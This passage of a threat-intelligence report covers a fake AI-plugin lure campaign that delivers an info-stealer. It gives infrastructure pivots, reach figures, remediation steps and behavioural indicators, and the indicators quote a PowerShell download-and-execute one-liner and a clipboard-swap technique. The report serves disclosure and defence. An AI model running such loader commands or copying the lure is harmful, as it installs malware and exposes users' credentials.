| supportpromo[.]shop | registration and name servers | Censys | no documented query |
| supportpromo[.]shop | JARM | Shodan | not collected (needs a connection to the host) |
| supportpromo[.]shop | JARM | Censys | not collected (needs a connection to the host) |
| tech-nano-plugins[.]net | address and country | Shodan | no documented query |
| tech-nano-plugins[.]net | address and country | Censys | no documented query |
| tech-nano-plugins[.]net | AS number and name | Shodan | no documented query |
| tech-nano-plugins[.]net | AS number and name | Censys | no documented query |
| tech-nano-plugins[.]net | server header | Shodan | no documented query |
| tech-nano-plugins[.]net | server header | Censys | no documented query |
| tech-nano-plugins[.]net | page title | Shodan | no query (text cut, escaped or with a host name) |
| tech-nano-plugins[.]net | page title | Censys | no query (text cut, escaped or with a host name) |
| tech-nano-plugins[.]net | HTTP status | Shodan | http.status:520 |
| tech-nano-plugins[.]net | HTTP status | Censys | no documented query |
| tech-nano-plugins[.]net | PTR | Shodan | no documented query |
| tech-nano-plugins[.]net | PTR | Censys | no documented query |
| tech-nano-plugins[.]net | TLS issuer and valid from | Shodan | ssl.cert.issuer.cn:&#34;YE1&#34; |
| tech-nano-plugins[.]net | TLS issuer and valid from | Censys | no documented query |
| tech-nano-plugins[.]net | certificate hash | Shodan | not available from this source |
| tech-nano-plugins[.]net | certificate hash | Censys | not available from this source |
| tech-nano-plugins[.]net | SHA-256 of the main document | Shodan | not available from this source |
| tech-nano-plugins[.]net | SHA-256 of the main document | Censys | not usable (error page) |
| tech-nano-plugins[.]net | favicon SHA-256 and Shodan form | Shodan | not available |
| tech-nano-plugins[.]net | favicon SHA-256 and Shodan form | Censys | not available |
| tech-nano-plugins[.]net | registration and name servers | Shodan | no documented query |
| tech-nano-plugins[.]net | registration and name servers | Censys | no documented query |
| tech-nano-plugins[.]net | JARM | Shodan | not collected (needs a connection to the host) |
| tech-nano-plugins[.]net | JARM | Censys | not collected (needs a connection to the host) |

### Pivots

| query | kind | run day | public hosts in the results | scans of them | first scan | last scan |
| --- | --- | --- | --- | --- | --- | --- |
| hash:109987ee4694cdb9187b7a3292f8bebfb2d0a5d9da65844a66fe5b736deaf7b0 | document hash | 2026-12-17 | 192[.]162[.]199[.]246, 192[.]162[.]199[.]249, appget29[.]tools, appkit69[.]lol, appload19[.]tools, pkgload2[.]tools, quickrun31[.]cc | 15 | 2026-09-11 | 2026-12-15 |
| page.ip: (for appload19[.]tools) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:appload19[.]tools | sibling name (weak) | 2026-12-17 | appload19[.]tools | 7 | 2026-12-02 | 2026-12-15 |
| hash: (for dev-gitools[.]pro) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for dev-gitools[.]pro) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:dev-gitools[.]pro | sibling name (weak) | 2026-12-17 | dev-gitools[.]pro | 2 | 2026-12-07 | 2026-12-15 |
| hash: (for getpkg0[.]tools) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for getpkg0[.]tools) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:getpkg0[.]tools | sibling name (weak) | 2026-12-17 | getpkg0[.]tools | 4 | 2026-11-12 | 2026-12-02 |
| hash:1b7ffa5bbd3755c08ab65f53b25b80f47d6fa12c9db5a3c7e403e5222931935c | document hash | 2026-12-17 | my-pluginshare[.]net, plugin-share[.]net | 4 | 2026-12-08 | 2026-12-16 |
| page.ip: (for my-pluginshare[.]net) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:my-pluginshare[.]net | sibling name (weak) | 2026-12-17 | my-pluginshare[.]net | 1 | 2026-12-08 | 2026-12-08 |
| page.ip: (for plugin-share[.]net) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:plugin-share[.]net | sibling name (weak) | 2026-12-17 | plugin-share[.]net | 3 | 2026-12-09 | 2026-12-16 |
| hash: (for plugin-tool[.]pro) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for plugin-tool[.]pro) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:plugin-tool[.]pro | sibling name (weak) | 2026-12-17 | plugin-tool[.]pro | 14 | 2026-12-01 | 2026-12-01 |
| hash:db0562ea069a759463041da330ca7080e016a6416476e2fc3fce79e353dc1702 | document hash | 2026-12-17 | share-plugins[.]com | 1 | 2026-11-18 | 2026-11-18 |
| page.ip: (for share-plugins[.]com) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:share-plugins[.]com | sibling name (weak) | 2026-12-17 | share-plugins[.]com | 1 | 2026-11-18 | 2026-11-18 |
| hash:742cfc50af5b1bf955e67fa07536e202c5ca1782832127c2ca683d2162e313be | document hash | 2026-12-17 | supportpromo[.]shop | 1 | 2026-11-25 | 2026-11-25 |
| page.ip: (for supportpromo[.]shop) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:supportpromo[.]shop | sibling name (weak) | 2026-12-17 | supportpromo[.]shop | 2 | 2026-11-21 | 2026-11-25 |
| hash: (for tech-nano-plugins[.]net) | document hash | 2026-12-17 | not run: error page | - | - | - |
| page.ip: (for tech-nano-plugins[.]net) | shared address (weak) | 2026-12-17 | not run: shared network | - | - | - |
| page.apexDomain:tech-nano-plugins[.]net | sibling name (weak) | 2026-12-17 | tech-nano-plugins[.]net | 1 | 2026-12-16 | 2026-12-16 |

### Related names

| name | where | found by |
| --- | --- | --- |
| 192[.]162[.]199[.]246 | in another case: windows-defender-cc-lure-repos (claim audit due) | document hash |
| 192[.]162[.]199[.]249 | in another case: windows-defender-cc-lure-repos (claim audit due) | document hash |
| appget29[.]tools | in another case: windows-defender-cc-lure-repos (claim audit due) | document hash |
| appkit69[.]lol | in another case: windows-defender-cc-lure-repos (claim audit due) | document hash |
| appload19[.]tools | in this case | document hash, sibling name |
| dev-gitools[.]pro | in this case | sibling name |
| getpkg0[.]tools | in this case | sibling name |
| my-pluginshare[.]net | in this case | document hash, sibling name |
| pkgload2[.]tools | in another case: windows-defender-cc-lure-repos (claim audit due) | document hash |
| plugin-share[.]net | in this case | document hash, sibling name |
| plugin-tool[.]pro | in this case | sibling name |
| quickrun31[.]cc | in another case: windows-defender-cc-lure-repos (claim audit due) | document hash |
| share-plugins[.]com | in this case | document hash, sibling name |
| supportpromo[.]shop | in this case | document hash, sibling name |
| tech-nano-plugins[.]net | in this case | sibling name |

Limits: urlscan shows only what somebody scanned, and scans are submitted by third parties; counts are scans, not victims; a hash that matches nothing proves little (scripts served only to non-browser requests are never scanned); shared hosting makes an address pivot weak; the Shodan and Censys strings were not run.

### Reach

We found no figure for how many people ran the command, and none of the numbers below counts victims. YouTube's record showed 10,341 views of the video on 2026-12-12 (verified, as a count of views). The guide page on `rekonise[.]com` showed 4,515 views, 965 unlocks and the line "+702 this week", without saying which counter that belongs to, when we loaded it the same day (verified, as the site's own counters). An unlock is an event in which a visitor was handed the hidden link, not a distinct person and not an infection. We have not seen that the hidden link leads to the fake page either. Public urlscan.io scans number two for `plugin-share[.]net`, one for `share-plugins[.]com`, two for `supportpromo[.]shop`, fourteen for `plugin-tool[.]pro` and six for `appload19[.]tools` (verified on urlscan.io without a key on 2026-12-12). Each scan was made because a person or a tool submitted an address, so these counts are not victims either. The write-up describes one infected computer, and that is the author's account (not verified by us).

## Behavioural indicators

These rows come from the page, from the Windows script as run under stubs and the Mac script as read in our sandbox, and from the static read of papagey.exe, and none of them was observed on a victim's computer.

| Behaviour | Where to look | What it looks like |
|---|---|---|
| The copied command differs from the one on the page | The clipboard after pressing Copy, the page's `/api/install` answer | The page shows `&claude[.]com/plugin` or `echo claude[.]com/plugin`, and the clipboard receives `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)` or a base64 line |
| A downloaded script run from PowerShell | PowerShell script-block logging, where it is switched on | `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)`, or the same pattern with `supportpromo[.]shop` from the November page |
| The loader script fetched over plain HTTP | Proxy and DNS logs | `dev-gitools[.]pro`, with the archive under an `/aiplug/` path |
| An archive unpacked and a program started from it | Process start records | Expand-Archive followed by Start-Process on papagey.exe, 840,192 bytes in our copy |
| A script piped into bash on a Mac | Proxy and DNS logs, Terminal history | A base64 line that decodes to curl fetching from `appload19[.]tools` into bash, or `getpkg0[.]tools` from the November page |
| A server name inside papagey.exe | File analysis, DNS logs | `tech-nano-plugins[.]net`, port 443, decoded from the program's strings and never seen in use by us |

## What to do

**If you ran the command**

- Take the computer off the network, and from a different device that you trust change the passwords you used or saved in its browsers, starting with e-mail and banking, and sign out every other session.
- Treat every site where you were signed in on that computer as exposed, since the write-up describes stolen sessions being used within hours.
- Reinstalling Windows is the safer course, because we could not see everything the program does once it runs.
- On a Mac we do not know what the script installs, so take the same steps with the passwords and sessions and have the computer checked.

**For defenders**

- Search proxy and DNS logs for `plugin-share[.]net`, `my-pluginshare[.]net`, `share-plugins[.]com`, `dev-gitools[.]pro`, `plugin-tool[.]pro`, `supportpromo[.]shop`, `appload19[.]tools`, `getpkg0[.]tools` and `tech-nano-plugins[.]net`. Finding nothing does not prove that a computer is clean.
- Search files for papagey.exe and for the hash given above, and keep in mind that the write-up's copy has different bytes under the same name.
- A dllhost.exe started by papagey.exe would fit our reading of the program, an inference from its strings that we never saw running.
- Tell users that a page which asks them to paste a command into PowerShell or Terminal to get an AI subscription is a warning sign, and that what the Copy button puts on the clipboard can differ from the text on the screen.

## How this was found

A one-time sort of 231 domains, each named in the README of exactly one small GitHub account, brought up `dev-gitools[.]pro`. That domain is named in the public repository fake-ai-plugin-infostealer, a write-up of an infection that cites the video as the place where the lure was offered. We credit that write-up for pointing us to the campaign, and the rest of this page rests on public urlscan.io scans, RDAP, YouTube's own record of the video, our sandbox loads and our static read of papagey.exe.

## Limits

Our sandbox loaded the landing pages and the loader hosts, ran the Windows loader script under stubs and blocked the start of papagey.exe, and we read the Mac script without running it. We read papagey.exe statically and did not run it, so its injection into dllhost.exe, its role as an info-stealer and the role of `tech-nano-plugins[.]net` are inferred from decoded strings, and we did not contact that server. We did not see where the guide's hidden link leads, what a real Mac receives or which malware family this is, and we did not check the write-up's own account. We cannot say who runs these hosts, who posted the video or how many people ran the command.

## Reading the indicators

- Each host is listed by its role, where a fake plugin page host serves the page with the Copy button, a loader script host serves the script that the copied command fetches, and the decoded server name is the name read out of papagey.exe.
- The hashes on this page come from the copies our sandbox and analysis machine received on 2026-12-12. The write-up's archive and program have other hashes, and we have not shown how the two files relate.

## Indicators

9 indicators, listed in [indicators.csv](indicators.csv).

| Role | Count |
| --- | --- |
| loader script host | 5 |
| fake plugin page host | 3 |
| decoded server name | 1 |
